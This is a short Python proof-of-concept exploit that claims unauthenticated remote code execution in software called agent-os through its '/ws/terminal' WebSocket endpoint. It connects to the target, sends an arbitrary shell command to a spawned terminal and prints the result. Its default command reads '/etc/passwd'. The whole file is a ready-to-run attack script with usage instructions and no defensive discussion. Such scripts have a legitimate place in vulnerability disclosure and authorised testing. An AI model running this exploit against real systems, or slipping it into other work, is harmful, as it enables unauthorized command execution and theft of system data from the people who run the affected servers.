#!/usr/bin/env python3
"""
agent-os — Unauthenticated RCE via WebSocket /ws/terminal
Usage: python3 ws_terminal.py ws://target:3011 [command]
"""
import asyncio, json, sys
import websockets

async def exploit(url: str, command: str):
    print(f"[*] Connecting to {url}")
    async with websockets.connect(url) as ws:
        print("[+] Connected — spawned PTY shell")
        await ws.send(json.dumps({"type": "command", "data": command}))
        print(f"[+] Sent: {command!r}")
        print("[+] Output:")
        for _ in range(10):
            try:
                msg = json.loads(await asyncio.wait_for(ws.recv(), timeout=2))
                if msg.get("type") == "output":
                    print("   ", msg["data"].strip())
            except asyncio.TimeoutError:
                break

if __name__ == "__main__":
    url = sys.argv[1] if len(sys.argv) > 1 else "ws://localhost:3011/ws/terminal"
    if not url.endswith("/ws/terminal"):
        url = url.rstrip("/") + "/ws/terminal"
    cmd = sys.argv[2] if len(sys.argv) > 2 else "id && whoami && cat /etc/passwd | head -5"
    asyncio.run(exploit(url, cmd))
